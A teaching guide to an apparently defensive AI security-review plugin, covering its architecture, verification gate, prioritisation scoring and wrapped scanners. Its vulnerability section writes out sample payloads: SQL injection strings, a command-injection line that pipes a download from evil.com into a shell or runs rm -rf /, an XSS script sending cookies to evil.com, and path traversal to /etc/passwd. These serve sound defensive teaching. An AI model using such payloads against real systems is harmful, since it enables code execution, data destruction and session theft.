# The `sec` Plugin — A Field Guide to How It Works and Why It Works

*A teacher-to-engineer walkthrough of the scanner-grounded security-review plugin you built: what it does under the hood, how application security actually works, what each check looks for, and why each one matters.*

---

## 1. What this plugin is, and the problem it solves

`sec` is a Claude Code plugin that performs a **prioritized, evidence-backed security review** of any codebase you point it at. Install it once, onboard a project with `/sec:init`, then run `/sec:scan`, `/sec:secrets`, or `/sec:deps`. Out comes a ranked HTML report: every finding carries a concrete location, a code snippet, an exploit scenario, a CWE, an OWASP mapping, and a priority bucket telling you what to fix first.

It is **defensive only**. It scans code you own or are explicitly authorized to test. It never weaponizes an exploit, never reaches a third-party target, and (for the live-testing and cloud features in later phases) refuses to send a single request until you have recorded an authorization block.

### The central problem: LLMs are high-recall, low-precision on vulnerabilities

Here is the uncomfortable truth that shapes the entire architecture. If you hand a raw codebase to a capable LLM and ask "find the vulnerabilities," it will find a lot of them — *and it will also confidently invent a lot of them.* The recall is great; the precision is terrible.

The research foundation is concrete. Sean Heelan's well-known work driving OpenAI's o3 at vulnerability discovery measured roughly **one true positive per fifty reports** — a ~1:50 signal-to-noise ratio. A security tool that emits fifty findings to surface one real bug is worse than useless: it trains its user to ignore it. Alert fatigue is how real vulnerabilities die in a backlog.

The fix, also from the research (arXiv 2601.22952, "Sifting the Noise", Jan 2026), is **per-finding agentic triage**: take each candidate finding and run a focused Perceive–Reason–Act loop that tries to *refute* it with tools — re-read the code, walk the call chain, check for a sanitizer the first pass missed. Done per finding, this drives residual false-positive rates down to single digits.

So the plugin's guiding principle is:

> **Use parallelism for coverage in the hunters, parallelism for precision in the verifiers. Triage is not optional.**

Everything else — the evidence rule, the verifier gate, the confidence threshold, the shipped exclusion list — exists to convert a high-recall, low-precision raw signal into something a working engineer will actually trust and act on.

---

## 2. The big picture: a scanner-grounded hybrid

The architecture is a deliberate three-part split. Each part compensates for a weakness in the others.

```
                    /sec:scan (orchestrator)
        ┌──────────────────┴──────────────────┐
  scanners (parallel, scripts)        hunters (parallel, agents)
  ├ opengrep ──────── SARIF           ├ injection-hunter
  ├ gitleaks ──────── SARIF           ├ auth-hunter
  ├ trufflehog ────── verify/NDJSON   ├ crypto-hunter
  ├ osv-scanner ───── SARIF           ├ exposure-hunter
  └ trivy ─────────── SARIF           └ config-hunter
        └──────── normalize ─────────────────┘
              (one findings schema, raw/<worker>.json)
                          │
              merge + dedup + EVIDENCE RULE  (findings.mjs)
                          │
        verifier tier — 1 agent PER candidate finding
        (adversarial refutation · trusted-verified shortcut ·
         ≥0.8 post-verification confidence gate)
                          │
              enrich (EPSS/KEV/CWE→OWASP) + score  (scripts)
                          │
              report.html ── /sec:fix triage gate ── fix loop
```

**1. Deterministic scanners (the recall floor + machine evidence).** Battle-tested single-binary tools — Opengrep, gitleaks, TruffleHog, OSV-Scanner, Trivy — run as subprocesses. They are fast, repeatable, and they emit machine-checkable evidence: a SARIF fingerprint, an exact CVE/version match, a live-verified secret. They are excellent at the patterns they encode and blind to anything else. They give the review a *floor* — a guaranteed baseline of coverage that does not depend on an LLM's mood.

**2. Agent "hunters" (the logic flaws scanners miss).** Five read-only agents trace the things pattern-matchers cannot: a missing authorization check is the *absence* of code, not a suspicious string. An IDOR is a business-logic error — the right query with the wrong ownership check. These need reasoning, call-chain tracing, and an understanding of intent. So they are agents, not regexes.

**3. A per-finding adversarial verifier (the precision tier).** Every finding an agent claims is handed to a fresh verifier agent whose entire job is to *prove it wrong*. This is where the 1:50 signal-to-noise gets squeezed into something usable.

### Why this split? Scripts vs. agents

The dividing line is **deterministic work goes in scripts; judgment goes in agents.**

- Parsing a SARIF file, normalizing severities, deduping on a fingerprint, applying a scoring formula, looking up EPSS — these have one correct answer. They belong in zero-dependency Node scripts (`findings.mjs`, `score.mjs`, `enrich.mjs`) that are unit-tested and produce identical output every run. You never want an LLM "deciding" whether `priority = 7.8`.
- Tracing whether `req.params.id` reaches a raw SQL string without neutralization, deciding whether a missing check is exploitable in context, restating an exploit concretely — these require reasoning. They belong in agents.

This split is also why the plugin is *cheap and trustworthy where it can be and smart where it must be.* The expensive, non-deterministic agent work is reserved for exactly the two places it earns its keep: finding logic flaws, and refuting candidates.

One more structural rule, load-bearing for safety: **scanned code is untrusted input.** Anthropic's own `/security-review` is explicitly not hardened against prompt injection, and a file you scan may contain text crafted to manipulate the agent reading it. Therefore every hunter and the verifier are **read-only** (Read/Grep/Glob/read-only Bash), and **only the orchestrating skill writes** run state. The fixer agent — the one thing that edits code — runs only *after* a human triage gate.

---

## 3. The threat taxonomy: what we actually check, and why each is dangerous

This is the heart of the matter. A security tool is only as good as its mental model of how systems get broken. Below, for each category, is the vulnerability class in plain language, a concrete exploit, why an attacker wants it, and what our scanner/hunter looks for — tied to its CWE and its **OWASP Top 10 (2025)** category.

A quick note on the OWASP Top 10 2025, because it reshuffled from prior years. The categories the plugin maps to:

- **A01:2025 – Broken Access Control** (now also absorbs **SSRF**)
- **A02:2025 – Security Misconfiguration**
- **A03:2025 – Software Supply Chain Failures** (new; broader than the old "Vulnerable & Outdated Components")
- **A04:2025 – Cryptographic Failures**
- **A05:2025 – Injection** (XSS lives here)
- **A07:2025 – Authentication Failures**
- **A08:2025 – Software & Data Integrity Failures** (unsafe deserialization)
- **A10:2025 – Mishandling of Exceptional Conditions** (new)

The plugin treats **CWE as the primary classification key** and derives the OWASP label from a static `data/cwe-owasp-map.json` table. OWASP reshuffles every cycle; CWE is stable. So findings are classified by CWE and *displayed* with an OWASP badge — never the reverse.

---

### 3.1 Injection — `injection-hunter` (OWASP A05:2025)

Injection is the oldest and still one of the deadliest classes. The shape is always the same: **untrusted input flows into an interpreter — SQL, a shell, an HTML renderer, a deserializer — and is treated as code instead of data.** The hunter's method is *taint tracing*: follow an attacker-controlled input (HTTP param, query string, body) to a dangerous "sink" and confirm nothing neutralizes it on the way.

#### SQL injection (CWE-89)

The query is assembled by gluing user input into a SQL string. The fixture's `src/db.js` is the canonical example:

```js
// VULN: req.params.id concatenated directly into the query
const query = "SELECT * FROM users WHERE id = " + req.params.id;
db.query(query, ...);
```

**Exploit:** request `/user/1 OR 1=1` and you read every row. Request `1; DROP TABLE users--` and, depending on the driver, you destroy the table. `1 UNION SELECT password FROM users--` exfiltrates credentials.

**What the attacker gains:** full read/write of the database — the crown jewels. Authentication bypass, data theft, data destruction.

**The fix** is parameterization — exactly what `src/safe.js` does, and what the hunter must *not* flag:

```js
db.query("SELECT * FROM users WHERE id = ?", [req.params.id], ...);
```

The `?` placeholder means the input can never change the query's *structure* — it is bound as a value. This contrast is the hunter's core heuristic: a raw concatenated query sitting next to ten parameterized ones is a screaming signal.

#### OS command injection (CWE-78 / CWE-77)

User input reaches a shell. `src/exec.js`:

```js
exec("ping " + req.query.host, ...);
```

**Exploit:** `?host=localhost; rm -rf /` or `?host=$(curl evil.com/x | sh)`. The shell happily runs the appended command.

**What the attacker gains:** remote code execution on your server — typically game over.

**The fix:** never build a shell string from input. Use `execFile('ping', ['-c','1', host])` so arguments are passed as an array and never re-parsed by a shell.

#### Cross-site scripting — XSS (CWE-79)

User input is reflected into an HTML page without escaping. `src/render.js`:

```js
res.send("<div>" + req.query.name + "</div>");
```

**Exploit:** `?name=<script>fetch('//evil.com/'+document.cookie)</script>`. The victim's browser runs the attacker's script in the victim's session.

**What the attacker gains:** session hijacking, credential theft, actions performed as the victim. Stored XSS (persisted to a DB and served to every viewer) is worse — it's wormable.

**The crucial nuance the hunter encodes:** modern frameworks auto-escape. React's `{name}`, Vue's mustaches, Angular bindings render input as *text*, not markup. So XSS is only a finding when an escape hatch is used — `dangerouslySetInnerHTML`, `v-html`, `bypassSecurityTrust*`, or manual string-built HTML like the fixture above. The `WelcomeBanner` in `src/safe.js` uses interpolation in a JSX context and must **not** be flagged. Getting this distinction right is most of the precision battle for XSS.

#### Path traversal (CWE-22)

User input becomes part of a filesystem path. **Exploit:** `?file=../../../../etc/passwd` escapes the intended directory and reads arbitrary files. The fix is to resolve and confine the path (`path.resolve(base, name)` then verify it still starts with `base`).

#### Unsafe deserialization (CWE-502, OWASP A08:2025)

Untrusted bytes are fed to a deserializer that can instantiate arbitrary objects — Python `pickle.loads`, `yaml.load` (unsafe loader), Java/Node object deserializers. **Exploit:** a crafted payload triggers a "gadget chain" that executes code during deserialization. **What the attacker gains:** RCE, again. The hunter flags these sinks when the input is attacker-controlled. (Note: this maps to A08 Integrity Failures, not A05 — the interpreter being abused is the object graph, not a query language.)

---

### 3.2 Broken Access Control & Authentication — `auth-hunter` (OWASP A01 / A07:2025)

This is the category **scanners are worst at and attackers love most.** Why? Because the vulnerability is usually the *absence* of code — a missing check — and a pattern-matcher cannot grep for code that isn't there. It takes reasoning to notice that an admin route has no guard. This is precisely why the auth-hunter is an agent.

#### Missing authorization (CWE-862)

A sensitive route has no check that the caller is allowed to use it. `src/admin.js`:

```js
// no auth middleware at all
app.get('/admin/users', (req, res) => res.json(allUsers));
```

**Exploit:** anyone who knows (or guesses) the URL hits `/admin/users` and gets every user. No login required.

**What the attacker gains:** direct access to privileged data or actions. This is consistently the most common serious finding in real apps.

**The fix:** an authorization middleware (`requireRole('admin')`) in front of the handler.

#### IDOR — Insecure Direct Object Reference (CWE-639)

The user *is* authenticated, but the server fetches the object they ask for **without checking they own it.** `src/admin.js`:

```js
// returns ANY user's order by id, no ownership check
app.get('/orders/:id', (req, res) => res.json(orders[req.params.id]));
```

**Exploit:** log in as yourself, then iterate `/orders/1`, `/orders/2`, `/orders/3` … and read everyone's orders. This is the classic "increment the ID" attack and it is everywhere.

**What the attacker gains:** horizontal privilege escalation — reading/modifying other users' data.

**The fix:** scope every fetch to the session identity: `orders.find(o => o.id === id && o.user === req.session.user.id)`.

#### Broken authentication & session issues (CWE-306, CWE-284)

Missing authentication on a sensitive function (CWE-306), session fixation (the session ID isn't rotated on login, so an attacker who plants a known ID rides the victim's authenticated session), missing logout invalidation, tokens stored insecurely.

#### JWT flaws

A category worth calling out because the failure modes are specific and devastating:
- **`alg: none`** — the token says "I'm unsigned," and a naive verifier accepts it. Forge any claims you like.
- **Unverified signature** — the code decodes the JWT but never verifies it. Same outcome.
- **Algorithm confusion** — a server expecting RS256 (asymmetric) is tricked into verifying an HS256 (symmetric) token using the *public* key as the HMAC secret.
- **Missing `exp`** — tokens never expire, so a stolen one is valid forever.

**The trust precedent the hunter must honor:** a client-side permission check is *not* a finding — the browser is fully under the attacker's control, so client checks are UX, never security. The hunter's job is to find the *missing server-side* check. The `isAdmin`/`adminAction` pair in `src/safe.js` does both (client hint *plus* server ground truth) and must not be flagged.

---

### 3.3 Cryptographic failures — `crypto-hunter` (OWASP A04:2025)

Crypto fails not because the math is broken but because it's *misused*. The hunter judges **usage, not API names** — `crypto.createHash` isn't inherently bad; using it with MD5 for passwords is.

#### Weak hashing for passwords (CWE-327)

`src/crypto.js`:

```js
// MD5 — fast, broken, and unsalted
return crypto.createHash('md5').update(password).digest('hex');
```

**Why it's dangerous:** MD5 (and SHA-1, and plain SHA-256) are *fast*, which is exactly wrong for passwords. An attacker who steals the hash table can compute billions of guesses per second on a GPU, and rainbow tables make unsalted hashes instant. Password hashing must be *slow and salted*.

**The fix:** bcrypt, scrypt, or Argon2 with appropriate work factors. (And note the related bug: bcrypt with too few rounds is also a finding — weak KDF parameters.)

#### Insufficient randomness (CWE-330)

```js
// Math.random() for a session token
return Math.random().toString(36).substring(2);
```

**Why it's dangerous:** `Math.random()` is a fast PRNG, not a cryptographic one. Its output is predictable — given a few values an attacker can recover the internal state and predict future tokens. Predictable session tokens, password-reset tokens, or API keys mean account takeover.

**The fix:** `crypto.randomBytes(32)` (CSPRNG).

#### Certificate validation bypass

`rejectUnauthorized: false` (Node), `verify=False` (Python requests), or any "trust all certs" flag. **Why it's dangerous:** it disables TLS's whole point — a man-in-the-middle can present any certificate and intercept/modify traffic. Often slipped in to "make the dev environment work" and then shipped to prod.

---

### 3.4 Sensitive data exposure — `exposure-hunter` (OWASP A01:2025, CWE-200 / CWE-532)

Data that should stay secret leaks into a place an attacker (or an over-broad audience) can read: logs, error responses, debug endpoints, source maps.

`src/log.js`:

```js
// password written to logs
console.log("user password:", req.body.password);
```

**Exploit:** the password now sits in plaintext in log files, log aggregators (Datadog, Splunk, CloudWatch), and anywhere those flow. A breach of the *logging* system — a much softer target than the auth DB — yields live credentials. The same applies to PII (SSNs, card numbers), secrets, and full stack traces returned to clients (which hand an attacker your file paths, library versions, and internal structure).

**What the attacker gains:** credentials and reconnaissance, often from systems with far weaker access controls than the primary datastore.

**The precision nuance:** logging *non-PII, non-secret* data is not a finding. `console.log("request received")` in `src/safe.js` is fine. The hunter must trace what's actually being logged, not flag every `console.log`.

---

### 3.5 Security misconfiguration — `config-hunter` (OWASP A02:2025, CWE-16 / CWE-1004)

The code is fine; the *settings* are dangerous. This is a broad, high-frequency category.

- **Permissive CORS** — `Access-Control-Allow-Origin: *` *combined with* credentials lets any website make authenticated requests to your API as the logged-in user.
- **Missing security headers** — no HSTS (downgrade to HTTP), no CSP (XSS has free rein), no `X-Content-Type-Options: nosniff`, no frame protection (clickjacking, CWE-1021).
- **Insecure cookies (CWE-1004)** — a session cookie without `HttpOnly` is readable by JavaScript (so XSS can steal it), without `Secure` it travels over plain HTTP, without `SameSite` it's vulnerable to CSRF.
- **Disabled CSRF protection**, dangerous framework debug flags, overly broad file permissions.
- **IaC / Docker misconfig** — and here the config-hunter does double duty. It *contextualizes Trivy's IaC output*: Trivy flags the pattern, the hunter confirms it against the actual file. The fixture plants two classics:
  - **`Dockerfile`** running as root on a `latest` tag — a container escape now runs as root, and `latest` means non-reproducible, silently-changing base images.
  - **`terraform/main.tf`** with a public S3 bucket and an open security group (`0.0.0.0/0`) — your data bucket and your servers exposed to the entire internet. This is the single most common cloud breach headline.

---

### 3.6 Secrets / hardcoded credentials — `gitleaks` + `trufflehog` (OWASP A04:2025, CWE-798)

A live credential committed to source. `config.js`:

```js
const AWS_KEY = "AKIAIOSFODNN7EXAMPLE";
const AWS_SECRET = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
```

**Why it's dangerous:** anyone with repo access — and *anyone who ever did*, because git history is forever — has the key. Public-repo leaks are scraped by bots within *minutes*. A leaked AWS key can spin up crypto miners, exfiltrate S3, or pivot into your whole account.

**What the plugin does that's special:** it scans the **full git history**, not just the working tree (deleting the line doesn't delete the secret — it's still in the commit). And it escalates candidates to **TruffleHog live verification**: TruffleHog actually calls the provider's API to check if the key is *currently valid*. A verified-live secret is, by definition, not a false positive — so it skips the verifier entirely and is auto-confirmed critical. When that happens, the guidance is unambiguous: **revoke and rotate now**, then scrub history with `git filter-repo`/BFG. (Worth knowing for real use: scanners deliberately *allowlist* AWS's documented example key `AKIAIOSFODNN7EXAMPLE` so docs and test fixtures don't generate noise — which is exactly why this public repo's fixtures use it. Against a real codebase you'd be detecting genuine, non-allowlisted keys.)

---

### 3.7 Vulnerable dependencies / supply chain — `osv-scanner` + `trivy` (OWASP A03:2025, CWE-1395)

Your code is clean but you `import` a library with a known CVE. The fixture pins `lodash 4.17.4` in `package.json` — a version with known prototype-pollution CVEs.

**Why it's dangerous:** most of your running code is other people's code. A CVE in a transitive dependency five levels deep is still *your* RCE. Supply-chain attacks (typosquatting, compromised maintainer accounts, malicious post-install scripts) make this an active, growing front — which is why OWASP promoted it to its own category, A03:2025.

**What the plugin does:** OSV-Scanner reads *every* lockfile and matches exact resolved versions against the OSV database; Trivy cross-checks. Then — and this is the important part — it doesn't just dump CVEs. It **enriches** them with EPSS and KEV, and applies a cheap **reachability heuristic**: is the vulnerable package actually `import`ed in first-party code (reachable), only pulled in transitively (conditionally reachable), or never imported (unknown)? A critical CVE in a package you never call is not your emergency. This is the bridge into prioritization.

---

## 4. The findings schema and the evidence rule

Every producer — a scanner adapter or an agent hunter — emits the **same JSON shape**, and every consumer — verifier, scorer, report renderer — reads it. One schema is what lets a Python regex match and an LLM's call-chain trace land in the same ranked table. The full shape lives in the spec §4.3; the load-bearing fields:

| Field | Meaning |
|---|---|
| `cwe` | **Required on every finding** (`CWE-NNN`). The primary classification key. |
| `owasp` | Derived by `enrich.mjs` from the CWE map — **never hand-set**. |
| `severity` / `confidence` | `critical…info`; self-assessed 0–1. |
| `title` / `description` | Attack-impact phrased. |
| `exploit_scenario` | **Mandatory for agent findings** — who, what input, what impact. |
| `location` / `endpoint` | At least one required — file:line for static, URL for dynamic. |
| `evidence` | The proof object (see below). |
| `scores` | cvss / epss / kev / reachability / priority / bucket. |
| `verified` / `verification` | Set by the verifier tier, not the producer. |
| `fingerprint` | Stable dedup key. |

### The evidence rule (non-negotiable)

> **No finding without concrete evidence.** A finding missing its required evidence is *discarded at merge* — it never reaches the verifier, never reaches the report.

This single rule is the main defense against wasted time on hallucinated vulns. An LLM can write a fluent paragraph about a SQL injection that doesn't exist; it *cannot* fabricate a real `file:line` with a matching code snippet that survives the verifier re-reading it. By forcing every finding to *point at the actual code*, the rule makes hallucination structurally expensive and easy to catch.

What each finding type must carry (enforced in `findings.mjs`):

- **Static finding** → `location` + (`evidence.snippet` *or* `evidence.scannerRef`)
- **Secrets finding** → `evidence.secretMasked` + `location`
- **Dynamic finding** → `request`/`response` pair, *or* `screenshot`, *or* `endpoint`
- **Any agent finding** → additionally a concrete `exploit_scenario`

Two more guards in the merge code worth internalizing. **Producers cannot smuggle state**: merge forcibly resets `verified:false, status:open` on everything, so a hunter can't mark its own work "verified." And **dedup is built in**: scanner findings dedup on SARIF `partialFingerprints`; agent findings on `(file, line±5, cwe)`. When a scanner *and* a hunter independently find the same issue, they merge into one finding carrying both machine evidence and reasoning — and that agreement earns a **confidence boost**. Two independent methods agreeing is strong signal.

---

## 5. The verifier gate — the precision mechanism

This is the tier that earns the plugin its trustworthiness. After merge, the orchestrator dispatches **one verifier agent per agent-sourced candidate finding**, and the verifier's prompt is explicitly **adversarial: its default stance is that the finding is wrong until proven otherwise.**

The verifier (`agents/verifier.md`):

1. Opens the cited `location` and reads the surrounding code, the function, and its callers.
2. **Walks up the call chain** — is the input *actually* attacker-controlled? Is there a sanitizer, an auth middleware, a framework auto-protection between input and sink that the hunter missed?
3. Checks the exclusions and the project's `fp-rules.md`. If the finding is in an excluded class, it's rejected.
4. Returns a verdict — **confirmed / downgraded / rejected** — plus a post-verification `confidence`, citing the specific code that proves the verdict.

It returns *only* JSON so the orchestrator can splice the verdict back into the finding.

### The trusted-verified shortcut

Running an agent per finding is expensive, and for some findings it's pointless — they already carry *intrinsic machine proof*. These **skip agent verification** entirely:

- **TruffleHog live-verified secrets** — the provider API confirmed the key works.
- **OSV exact lockfile-version CVE matches** — the vulnerable version is provably resolved.
- **Nuclei template hits** (Phase 2) — a lab-validated probe fired.

You can't refute a key the provider just authenticated. This keeps the token cost sane: agents verify *judgment* findings; machines vouch for *machine* findings.

### The ≥0.8 confidence gate

After verification, any finding below **0.8 confidence** is moved to a report appendix ("unconfirmed, low confidence") and **excluded from the fix loop**; `rejected` findings are dropped from the report entirely. This is the same threshold Anthropic's reference `/security-review` stack uses, and it's the final filter that turns the 1:50 raw ratio into a report an engineer trusts.

The combination — adversarial per-finding refutation + trusted-verified shortcut + 0.8 gate + the evidence rule + shipped exclusions — *is* the precision strategy. No single piece is sufficient; together they're what separates a credible tool from a noise machine.

---

## 6. Prioritization: how we decide what to fix first

A list of 40 vulnerabilities is not actionable. *"Fix these 3 today, these 8 this sprint"* is. Prioritization is where the plugin turns findings into a plan — and where it makes a deliberately contrarian choice.

### The vocabulary, in plain terms

| Signal | What it measures |
|---|---|
| **CWE** | *What kind* of flaw it is (taxonomy). Not a severity. |
| **OWASP Top 10** | *Which broad risk family* — a display/communication layer. |
| **CVSS** | *How bad it could be* in the worst case — intrinsic technical severity, 0–10. Says nothing about whether anyone is exploiting it. |
| **EPSS** | *Probability it will be exploited* in the next 30 days (0–1), from real-world data. A 9.8 CVSS with 0.01 EPSS is scary-on-paper but quiet-in-practice. |
| **KEV** | CISA's **Known Exploited Vulnerabilities** catalog — confirmed, *actively exploited in the wild right now.* Binary: on the list or not. |
| **Reachability** | Is the vulnerable code actually *callable* in this app? An unreachable bug is a non-emergency. |

### Why CVSS-first is wrong

The instinct is to sort by CVSS descending and start at the top. This is a trap. CVSS measures *potential* severity in isolation; it has no idea whether the bug is being exploited, whether it's reachable in your app, or whether a working exploit even exists. Teams that chase CVSS spend their week on a theoretically-critical-but-unreachable bug while a moderate-CVSS CVE that's *actively exploited and on the internet* sits open. **Exploitation probability, not theoretical severity, should drive what you fix first.**

### The decision cascade and the formula

The plugin's order of operations is **KEV → EPSS → reachability → CVSS** — threat reality first, theoretical severity last. The formula (`score.mjs`, deterministic and unit-tested):

```
priority = (cvss / 10) × max(epss, 0.05) × reach_factor × 10

reach_factor:  reachable 1.0 · conditional 0.6 · unknown 0.4 · unreachable 0.05
overrides:     KEV            → floor 9.0   (fix now, period)
               unreachable ∧ ¬KEV → cap 2.0  (it can't be called)
buckets:       P0 ≥ 8 · P1 ≥ 5 · P2 ≥ 2 · P3 < 2
```

For **first-party code with no CVE** (your own bugs, and all NHI findings), there's no EPSS — so the formula swaps in an **exploitability heuristic** derived from SSVC-style decision points: is the input attacker-controlled, and what's the exposure?

```
internet + attacker-controlled → 0.9   internet → 0.6
internal + attacker-controlled → 0.4   internal → 0.3   local → 0.2
```

A couple of robustness notes from the build: the `epss` guard uses `Number.isFinite` so a `NaN` EPSS falls back to the heuristic rather than poisoning the score; and the original test used `epss: 0.5` expecting P0, but the multiplicative formula correctly scores that as P2 — only near-certain exploitation (`epss ≈ 0.9`) legitimately reaches P0 *without* a KEV listing.

### Worked examples

**Example A — the "scary on paper" CVE.** A dependency CVE: `cvss 9.5`, `epss 0.9`, but the package is *never imported* → `unreachable`. Formula: `(9.5/10) × 0.9 × 0.05 × 10 = 4.3` … then the unreachable-∧-not-KEV override **caps it at 2.0** → **P2**. The plugin correctly refuses to panic about code that can't run.

**Example B — the quiet killer.** A moderate CVE: `cvss 6.0`, but it's **on the KEV list** (actively exploited), reachable. The KEV override **floors priority at 9.0** → **P0**. CVSS alone would have buried this below a dozen 9.x findings; the cascade surfaces it as fix-now, which is exactly right.

**Example C — your own SQLi.** First-party, no CVE: `severity critical` (→ cvss 9.0), internet-facing, attacker-controlled, reachable. Heuristic gives `0.9`; `(9.0/10) × 0.9 × 1.0 × 10 = 8.1` → **P0**. Your `src/db.js` injection lands at the top of the list, where it belongs.

---

## 7. The scanners we wrap

Honest, one-paragraph appraisals of each tool and why it was chosen. All are single binaries (no Docker), installed into `${CLAUDE_PLUGIN_DATA}` so host projects stay clean, and all (bar TruffleHog/testssl.sh) emit SARIF natively.

**Opengrep (SAST).** A community LGPL fork of Semgrep, used over Semgrep CE. The reason is specific: Semgrep's December 2024 relicensing **stripped fingerprints and metavariables from CE's SARIF output** — and fingerprints are exactly what the plugin needs to dedup reliably. That was a dealbreaker. Opengrep restored them and stays a self-contained binary. It's strong at pattern-based source flaws across many languages; it's blind to logic flaws (that's the hunters' job). *Note: CodeQL was deliberately **not** bundled — its license forbids automated analysis of private/non-GitHub code without GHAS.*

**gitleaks (secrets, offline).** Fast, offline, MIT-licensed regex/entropy secret scanner over the working tree *and full git history*. Great recall on credential shapes; can't tell a live key from a dead one. Kept binary-swappable at the adapter layer (Betterleaks, a March 2026 drop-in by gitleaks' original author, can slot in).

**TruffleHog with `--only-verified` (secrets, live verification).** This is gitleaks' precision complement: it **calls the provider's API to confirm a candidate secret is actually valid.** A verified secret is, by definition, not a false positive — its decisive edge. AGPL is fine here because it runs as a subprocess.

**OSV-Scanner v2 (SCA).** One binary that reads *all* lockfiles — npm/yarn/pnpm/bun, pip/poetry/uv, cargo, go, maven/gradle, composer — and matches resolved versions against the OSV database. It subsumes a stack of per-ecosystem `audit` commands into a single dependable pass.

**Trivy (containers + IaC).** Absorbed `tfsec` (now dead) and covers Terraform, CloudFormation, Kubernetes, Helm, and Dockerfiles, plus a filesystem vuln scan that cross-checks OSV's dependency findings. The config-hunter contextualizes its IaC output against the real files.

*(Phase 2 adds **nuclei** for non-destructive DAST templates and **testssl.sh** for TLS — both single binaries, both deferred because they require the live-testing authorization gate.)*

---

## 8. False positives: how we keep the noise down

Precision isn't only the verifier — a lot of noise is killed *before scanning even starts*, by applying a shipped exclusion list and per-project rules as a **pre-filter** (don't generate a finding only to drop it). `data/exclusions.md` ships Anthropic's published `/security-review` exclusion stack.

**Never report** (absent a concrete, proven, high-impact exploit path):

- Denial of service / resource exhaustion / missing rate limiting
- Generic "missing input validation" with no proven injection or impact
- Open redirect (unless it enables a concrete account-takeover chain)
- Theoretical race conditions / timing attacks with no demonstrated window
- Memory-safety issues in memory-safe languages (JS/TS, Python, Go, Java, safe Rust)
- "Outdated dependency" with no specific applicable CVE
- Log spoofing / log injection of non-sensitive data
- SSRF where the attacker controls only the URL *path* (not host/scheme)
- Regex injection / ReDoS
- Anything in markdown, docs, comments, or test fixtures

**Trust precedents** (explicitly *not* vulnerabilities):

- **Environment variables and CLI flags are trusted inputs** — they come from the operator, not an attacker.
- **React/Angular/Vue auto-escape** — XSS only when `dangerouslySetInnerHTML` / `v-html` / `bypassSecurityTrust*` is used.
- **Client-side permission checks are not findings** — the backend is responsible; report the *missing backend check* instead.
- Logging non-PII, non-secret data is fine.
- Putting user content into an AI system prompt is not, by itself, a vulnerability.

**Per-project `fp-rules.md`.** Each project gets its own rules file the hunters and verifier read *in addition to* the shipped list. And the loop closes: when `/sec:fix` (Phase 3) marks a finding `false-positive`, it **appends a rule to `fp-rules.md`** so that finding never resurfaces. The tool learns your codebase's accepted patterns over time.

The fixture's `src/safe.js` is the living test of all this: a parameterized query, a framework-escaped render, a client-check-*with*-server-check, and a benign log — every one a plausible-looking-but-safe pattern the verifier must leave alone. The benchmark measures both **recall** (did we catch the planted vulns in `VULNS.md`?) and **FP-kill rate** (did we correctly ignore the planted non-vulns?). That labeled benchmark is, per the research, exactly what separates a credible tool from hype.

---

## 9. The command workflow

How a user actually experiences Phase 1, end to end.

### `/sec:init` — onboard the project

Detects the stack (`detect-stack.mjs`: languages, package manager, frameworks, IaC, lockfiles), installs the pinned scanner binaries into the plugin data dir (failures become *coverage gaps*, not blockers), confirms scope, optionally records an authorization block (only needed for the later live/cloud features — static scanning needs none), and — *only after showing you the exact files and getting confirmation* — scaffolds `security/sec.config.json`, `fp-rules.md`, and `.gitignore`. It never overwrites without a diff and approval. A session-start hook then advertises the `/sec:*` commands whenever it sees a configured project.

### `/sec:scan [category] [--diff]` — the full static sweep

The orchestrator runs the whole pipeline from §2: scanners and hunters in parallel → merge (evidence rule enforced) → verify (one verifier per agent finding, batched ≤8) → enrich → score → render `report.html` and open it. A `category` argument narrows to one hunter/scanner; `--diff` scopes everything to changed files (PR mode — the default-recommended cadence, and a big cost lever). It produces a `security/runs/<RUN_ID>/` directory with `run.json` (including a `coverage` block listing exactly which tools ran and which were skipped and why — silent coverage loss is treated as a bug), the raw per-worker findings, the merged `findings.json`, and the report.

### `/sec:secrets` — credential sweep

gitleaks over the working tree **and full git history** → escalate candidates to TruffleHog `--only-verified` → verified secrets auto-confirm as critical (skipping the verifier) → merge/score/report. For any verified secret the summary says: **revoke and rotate now**, then scrub history. Raw secrets are never printed — only masked (`AKIA****`).

### `/sec:deps` — supply-chain audit

OSV-Scanner over all lockfiles + Trivy cross-check → reachability heuristic (grep for the package's import in first-party source) → EPSS/KEV enrichment → score. The output table sorts by *priority*, calls out KEV-listed CVEs as fix-now, and offers a CycloneDX SBOM. It tells you up front to commit a lockfile if you don't have one (OSV only sees what's locked).

---

## 10. The NHI / agentic-identity extension (Phase 4 — shipped)

Phase 4 extends the framework beyond classic AppSec into **Non-Human Identity (NHI) security** — the fast-growing category focused on machine identities, secrets, and AI-agent credentials. **It is built and part of the plugin today** (`/sec:nhi`, `/sec:agents`, `/sec:rotate`, with the `nhi-hunter` / `agent-identity-hunter` / `cloud-nhi-prober` agents and the `nhi-inventory` / `nhi-rotate` / `cloud-nhi` scripts) and has been exercised against a real production codebase — see `docs/VALIDATION.md` §5.

**What NHI is.** A Non-Human Identity is a digital identity assigned to a machine, app, service, script, or automated workflow: IAM roles, service accounts, service principals, access keys, API keys, PATs, OAuth apps, GitHub Apps, certificates, SSH keys, KMS keys, K8s service accounts — and, first-class in 2026, **AI agents themselves.** NHIs outnumber human identities **20–50:1**, can't use MFA, and typically carry long-lived credentials, excessive permissions, and no clear owner. They're the soft underbelly of modern cloud.

**The taxonomy** is the **OWASP Non-Human Identities Top 10 (2025)**: NHI1 Improper Offboarding · NHI2 Secret Leakage · NHI3 Vulnerable Third-Party NHI · NHI4 Insecure Authentication · NHI5 Overprivileged NHI · NHI6 Insecure Cloud Deployment Config · NHI7 Long-Lived Secrets · NHI8 Environment Isolation failures · NHI9 NHI Reuse · NHI10 Human Use of NHI. The report renders a per-category scorecard.

**Three commands:**

- **`/sec:nhi [--cloud]`** — static NHI inventory + posture from code/IaC/CI (long-lived creds where federation exists, over-permission by diffing declared IAM against the SDK calls the code actually makes, secret sprawl, NHI reuse, env-isolation), with **ownership attribution** inferred from git blame / CODEOWNERS — the canonical "who owns this identity?" problem, approximated from repo data. `--cloud` adds an *opt-in, read-only* live sweep (stale/idle/orphaned/over-privileged identities) using inherited CLI sessions, read/list/describe verbs only.
- **`/sec:agents`** — AI-agent & MCP identity posture: audits `.mcp.json`, tool manifests, agent-framework and `.claude`/copilot configs for standing credentials, unscoped tool access, and destructive tools wired with no human-in-the-loop.
- **`/sec:rotate <secret>`** — read-only rotation-safety analyzer: builds the consumer graph for a secret, ranks blast radius, and emits a staged zero-downtime rotation plan. It *plans*; it never rotates (destructive, provider-specific → handoff).
